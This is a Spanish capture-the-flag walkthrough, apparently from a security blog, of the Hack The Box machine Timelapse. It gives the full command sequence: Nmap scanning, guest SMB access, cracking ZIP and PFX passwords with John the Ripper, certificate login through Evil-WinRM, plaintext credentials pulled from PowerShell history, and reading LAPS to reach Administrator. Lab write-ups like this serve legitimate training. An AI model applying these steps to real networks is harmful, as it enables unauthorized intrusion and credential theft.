### 1. Reconocimiento

#### 1.1 Escaneo de puertos

Como primer paso, realizamos un escaneo de puertos con Nmap para identificar cuáles se encuentran abiertos en la máquina objetivo. Esto nos permite conocer qué servicios están disponibles y tener una idea inicial de cómo está configurado el sistema.

```
nmap -p- --open -Pn -n -sS -T5 10.129.116.15 -oN scan
```

**Resultado:**

```
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5986/tcp  open  wsmans
9389/tcp  open  adws
49667/tcp open  unknown
49673/tcp open  unknown
49674/tcp open  unknown
49695/tcp open  unknown
59035/tcp open  unknown
```

Como podemos observar, el escaneo nos devuelve varios puertos abiertos asociados a diferentes servicios. Algunos de ellos son especialmente interesantes, como Kerberos (88), LDAP (389) y SMB (445), ya que suelen estar presentes en entornos de Active Directory.

También encontramos algunos puertos cuyo servicio no pudo ser identificado por Nmap.

Con esta información ya tenemos una primera idea de los servicios que podrían estar ejecutándose en la máquina. Ahora vamos a realizar una enumeración más detallada para obtener información adicional y conocer mejor el entorno.

#### 1.2 Enumeración profunda

Antes de realizar una enumeración más detallada, vamos a extraer los puertos que encontramos en el escaneo anterior y guardarlos en una variable llamada `ports`. De esta manera, evitamos tener que escribir cada puerto manualmente al ejecutar el siguiente escaneo.

```
ports=$(cat scan | sed -n "7,24p" | cut -d"/" -f1 | tr '\n' ',' | sed 's/,$//')

echo $ports
```

Al ejecutar `echo $ports`, podemos comprobar que los puertos se guardaron correctamente:

```
53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49695,59035
```

Una vez tenemos todos los puertos identificados, realizamos un segundo escaneo con Nmap utilizando las opciones de detección de servicios, versiones y scripts NSE. Esto nos permitirá obtener información más detallada sobre los servicios que se están ejecutando en cada puerto.

```
nmap -p$ports -Pn -n -T5 $target -sSVC -oN scan2
```

**Resultado:**

```
PORT      STATE SERVICE           VERSION
53/tcp    open  domain            Simple DNS Plus
88/tcp    open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-12-18 00:03:10Z)
135/tcp   open  msrpc             Microsoft Windows RPC
139/tcp   open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp   open  ldap              Microsoft Windows Active Directory LDAP (Domain: timelapse.htb0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: timelapse.htb0., Site: Default-First-Site-Name)
3269/tcp  open  globalcatLDAPssl?
5986/tcp  open  ssl/http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_ssl-date: 2026-12-18T00:04:38+00:00; +7h59m58s from scanner time.
| tls-alpn:
|_  http/1.1
| ssl-cert: Subject: commonName=dc01.timelapse.htb
| Not valid before: 2021-10-25T14:05:29
|_Not valid after:  2022-10-25T14:25:29
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf            .NET Message Framing
49667/tcp open  msrpc             Microsoft Windows RPC
49673/tcp open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc             Microsoft Windows RPC
49695/tcp open  msrpc             Microsoft Windows RPC
59035/tcp open  msrpc             Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Al revisar los resultados, encontramos información bastante interesante. Por ejemplo:

- **Puerto 53 (DNS):** utiliza Simple DNS Plus, un servicio relacionado con la resolución de nombres de dominio.
- **Puerto 88 (Kerberos):** utiliza el servicio de autenticación Kerberos de Microsoft Windows.
- **Puerto 389 (LDAP):** Nmap identifica Microsoft Active Directory LDAP y nos revela el dominio `timelapse.htb`.
- **Puerto 445 (SMB):** encontramos el servicio de compartición de archivos de Microsoft Windows.
- **Puerto 5986 (WinRM):** utiliza Microsoft HTTPAPI y cuenta con un certificado SSL cuyo nombre común (Common Name) es `dc01.timelapse.htb`.

Otro dato importante aparece en la información general del escaneo: el nombre del equipo es `DC01` y el sistema operativo corresponde a Windows.

Con todos estos datos podemos identificar que estamos frente a un entorno de **Active Directory**, donde `DC01` parece ser el controlador de dominio.

Además, el escaneo nos muestra que SMB tiene habilitada y requiere la firma de mensajes (SMB Signing). Esta información también será útil durante las siguientes etapas de enumeración.

Ahora que conocemos mejor los servicios y tenemos identificado el dominio `timelapse.htb`, podemos continuar investigando el entorno en busca de información que nos permita avanzar.

#### 1.3 Enumeración del servicio SMB

Continuamos con la enumeración del servicio SMB, que permite compartir archivos y carpetas dentro de una red.

Nuestro objetivo es comprobar si podemos acceder a los recursos compartidos del equipo utilizando conexiones sin credenciales, primero mediante una autenticación anónima y después con el usuario `guest`.

**Primero probamos con el usuario anónimo:**

```
nxc smb $target -u '' -p '' --shares
```

**Resultado:**

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse1.png" style="max-width:100%; border-radius:8px;">

Como podemos observar, la autenticación anónima fue aceptada, pero no tenemos permisos para enumerar las carpetas compartidas. Por este motivo, vamos a realizar otra prueba utilizando el usuario `guest` y una contraseña vacía.

**Ahora probamos con el usuario guest:**

```
nxc smb $target -u 'guest' -p '' --shares
```

**Resultado:**

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse2.png" style="max-width:100%; border-radius:8px;">

En esta ocasión conseguimos enumerar correctamente los recursos compartidos.

Observamos que existen varias carpetas compartidas, pero la que más nos llama la atención es **Shares**, ya que nuestro usuario `guest` tiene permisos de lectura (`READ`).

Esto significa que podemos consultar el contenido de ese recurso compartido, por lo que será nuestro siguiente punto de investigación.

##### 1.3.1 Accediendo al recurso compartido

Una vez identificado el recurso compartido `Shares` con permisos de lectura, vamos a conectarnos utilizando `smbclient` para explorar su contenido.

```
smbclient -U "guest" //$target/Shares
```

Al conectarnos, nos encontramos dentro de una consola interactiva de SMB. Utilizamos el comando `dir` para listar los archivos y carpetas disponibles.

```
smb: \> dir

  .                                   D        0  Mon Oct 25 11:39:15 2021
  ..                                  D        0  Mon Oct 25 11:39:15 2021
  Dev                                 D        0  Mon Oct 25 15:40:06 2021
  HelpDesk                            D        0  Mon Oct 25 11:48:42 2021
```

Observamos que existen dos carpetas: `Dev` y `HelpDesk`.

Vamos a revisar primero la carpeta `Dev`:

```
smb: \> cd dev
smb: \dev\> dir

  .                                   D        0  Mon Oct 25 15:40:06 2021
  ..                                  D        0  Mon Oct 25 15:40:06 2021
  winrm_backup.zip                    A     2611  Mon Oct 25 11:46:42 2021
```

Dentro encontramos un archivo llamado `winrm_backup.zip`. Por su nombre, podemos sospechar que está relacionado con una copia de seguridad de información utilizada para acceder mediante WinRM.

Procedemos a descargarlo utilizando el comando `get`:

```
smb: \dev\> get winrm_backup.zip
getting file \dev\winrm_backup.zip of size 2611 as winrm_backup.zip
```

Una vez descargado, salimos de la consola SMB y comprobamos el contenido del archivo ZIP:

```
unzip winrm_backup.zip
```

El sistema nos solicita una contraseña para extraer el archivo `legacyy_dev_auth.pfx`. Al no disponer de ella, la extracción no puede completarse.

```
[winrm_backup.zip] legacyy_dev_auth.pfx password:
skipping: legacyy_dev_auth.pfx incorrect password
```

Esto nos indica que el archivo ZIP está protegido por contraseña y que necesitamos identificarla para acceder a su contenido.

El siguiente paso será analizar el archivo y obtener su hash para estudiar la posibilidad de recuperar la contraseña mediante herramientas como John the Ripper o Hashcat.

#### 1.4 Crackeo de contraseña

Como vimos anteriormente, el archivo `winrm_backup.zip` está protegido por contraseña y no podemos extraer su contenido directamente.

Para continuar, vamos a utilizar **zip2john**, una herramienta que permite extraer el hash de archivos ZIP protegidos por contraseña y prepararlo para analizarlo con John the Ripper.

```
zip2john winrm_backup.zip > hash
```

Al ejecutar el comando, obtenemos el hash y lo guardamos en un archivo llamado `hash`. Este archivo será utilizado posteriormente por John the Ripper.

**Ahora procedemos a utilizar John the Ripper para intentar recuperar la contraseña:**

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

En este comando utilizamos `rockyou.txt`, una lista de contraseñas bastante conocida que contiene diferentes combinaciones que John irá probando hasta encontrar una coincidencia.

**Resultado:**

```
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
supremelegacy    (winrm_backup.zip/legacyy_dev_auth.pfx)
1g 0:00:00:00 DONE (2026-12-17 12:51) 1.587g/s 5513Kp/s 5513Kc/s 5513KC/s surkerior..superkebab
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

Como podemos observar, John the Ripper consiguió encontrar una coincidencia y recuperar la contraseña: `supremelegacy`.

##### 1.4.1 Crackeo de contraseña del archivo PFX

Después de recuperar la contraseña del archivo ZIP, conseguimos extraer su contenido y encontramos un archivo llamado `legacyy_dev_auth.pfx`.

Al intentar consultar su contenido utilizando OpenSSL, observamos que también está protegido por contraseña.

```
openssl pkcs12 -info -in legacyy_dev_auth.pfx
```

**Resultado:**

```
Enter Import Password:
MAC: sha1, Iteration 2000
MAC length: 20, salt length: 20
Mac verify error: invalid password?
```

Como podemos observar, OpenSSL solicita una contraseña y no consigue verificarla. Esto nos indica que necesitamos obtener la contraseña correspondiente al archivo PFX.

Para ello, utilizamos **pfx2john**, una herramienta que permite extraer el hash de archivos PFX y prepararlo para analizarlo con John the Ripper.

```
pfx2john legacyy_dev_auth.pfx > hash_pfx
```

Una vez obtenido el hash, utilizamos nuevamente John the Ripper junto con la lista de contraseñas `rockyou.txt`:

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash_pfx
```

**Resultado:**

```
Using default input encoding: UTF-8
Loaded 1 password hash (pfx, (.pfx, .p12) [PKCS#12 PBE (SHA1/SHA2) 256/256 AVX2 8x])
Cost 1 (iteration count) is 2000 for all loaded hashes
Cost 2 (mac-type [1:SHA1 224:SHA224 256:SHA256 384:SHA384 512:SHA512]) is 1 for all loaded hashes
Will run 4 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
thuglegacy       (legacyy_dev_auth.pfx)
1g 0:00:00:30 DONE (2026-12-17 14:05) 0.03262g/s 105440p/s 105440c/s 105440C/s thuglife06..thsco04
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

En esta ocasión, John the Ripper consiguió encontrar una coincidencia y recuperar la contraseña del archivo PFX: `thuglegacy`.

### 2. Explotación

Ahora que conseguimos recuperar la contraseña del archivo PFX, podemos acceder a su contenido utilizando OpenSSL.

```
openssl pkcs12 -info -in legacyy_dev_auth.pfx
```

Al introducir la contraseña `thuglegacy`, OpenSSL nos permite visualizar la información almacenada dentro del archivo.

Entre los datos obtenidos encontramos:

- Una clave privada cifrada (`ENCRYPTED PRIVATE KEY`).
- Un certificado digital (`CERTIFICATE`).
- El nombre asociado al certificado: `Legacyy`.
- El correo electrónico asociado: `legacyy@timelapse.htb`.

Esto es interesante porque el archivo contiene un certificado digital y su correspondiente clave privada, elementos que podemos investigar para utilizarlos en un proceso de autenticación.

#### 2.1 Preparando el certificado para WinRM

Para continuar, vamos a separar el certificado y la clave privada del archivo PFX utilizando OpenSSL. Esto nos permitirá disponer de ambos elementos en archivos independientes.

Primero extraemos el certificado público:

```
openssl pkcs12 -in legacyy_dev_auth.pfx -clcerts -nokeys -out cert.pem
```

Después extraemos la clave privada:

```
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -nodes -out key.pem
```

Durante este proceso, OpenSSL solicitará la contraseña del archivo PFX.

Una vez obtenidos ambos archivos, podremos investigar su utilización con Evil-WinRM, una herramienta que permite establecer conexiones remotas con equipos Windows mediante el servicio WinRM.

Es importante tener en cuenta que la autenticación mediante certificado depende de la configuración del servidor y de los mecanismos de autenticación que tenga habilitados.

```
evil-winrm -i $target -S -c cert.pem -k key.pem
```

Obtenemos la bandera del usuario `legacyy`.

### 3. Post-Explotación

Una vez obtenida la sesión remota como el usuario `legacyy`, comenzamos a enumerar el sistema en busca de información que nos permita identificar posibles vías para obtener privilegios administrativos.

#### 3.1 Revisión del historial de PowerShell

Durante la enumeración decidimos comprobar si PowerShell había guardado un historial de los comandos ejecutados anteriormente.

Para conocer la ubicación del archivo utilizamos:

```
(Get-PSReadLineOption).HistorySavePath
```

El sistema nos devolvió la siguiente ruta:

```
C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

Al revisar el directorio encontramos un archivo llamado `ConsoleHost_history.txt`. Procedimos a consultar su contenido:

```
type ConsoleHost_history.txt
```

Entre los comandos registrados encontramos una serie de instrucciones relacionadas con la creación de una sesión remota utilizando credenciales alternativas:

```
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
invoke-command -computername localhost -credential $c -port 5986 -usessl -SessionOption $so -scriptblock {whoami}
```

Esto nos permitió identificar las credenciales del usuario `svc_deploy`.

**Nota:** aunque la contraseña se convierte a un objeto `SecureString` durante la ejecución del comando, en el historial quedó almacenada originalmente en texto plano.

#### 3.2 Enumeración del usuario svc_deploy

Después de identificar las credenciales, nuestro siguiente paso fue investigar los grupos a los que pertenece esta cuenta y conocer qué permisos tiene dentro del dominio.

Para ello ejecutamos:

```
net user svc_deploy
```

Entre la información obtenida encontramos:

```
Account active               Yes

Local Group Memberships      *Remote Management Use
Global Group memberships     *LAPS_Readers          *Domain Users
```

Lo más importante de este resultado es que `svc_deploy` pertenece al grupo **LAPS_Readers**.

Esto nos llamó la atención porque LAPS (Local Administrator Password Solution) permite administrar las contraseñas de las cuentas de administrador local de los equipos unidos al dominio.

Por tanto, investigamos si esta cuenta tenía permisos para consultar esas contraseñas.

#### 3.3 Obtención de la contraseña mediante LAPS

Para comprobarlo utilizamos NetExec con su módulo `laps`:

```
nxc ldap 10.129.116.15 -d timelapse.htb -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' --module laps
```

El resultado confirmó que las credenciales eran válidas y que podíamos consultar la información de LAPS:

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse3.png" style="max-width:100%; border-radius:8px;">

De esta manera obtuvimos la contraseña administrada por LAPS para el equipo `DC01`.

#### 3.4 Acceso como Administrator

Con la contraseña obtenida, probamos acceder mediante Evil-WinRM utilizando la cuenta `Administrator`:

```
evil-winrm -i 10.129.116.15 -u Administrator -p '<contraseña_LAPS>' -S
```

<img src="/budahacksecurity/uploads/md_images/timelapse/timelapse4.png" style="max-width:100%; border-radius:8px;">

De esta manera conseguimos acceso como `Administrator` y pudimos leer la flag de `root`, completando así la máquina Timelapse.
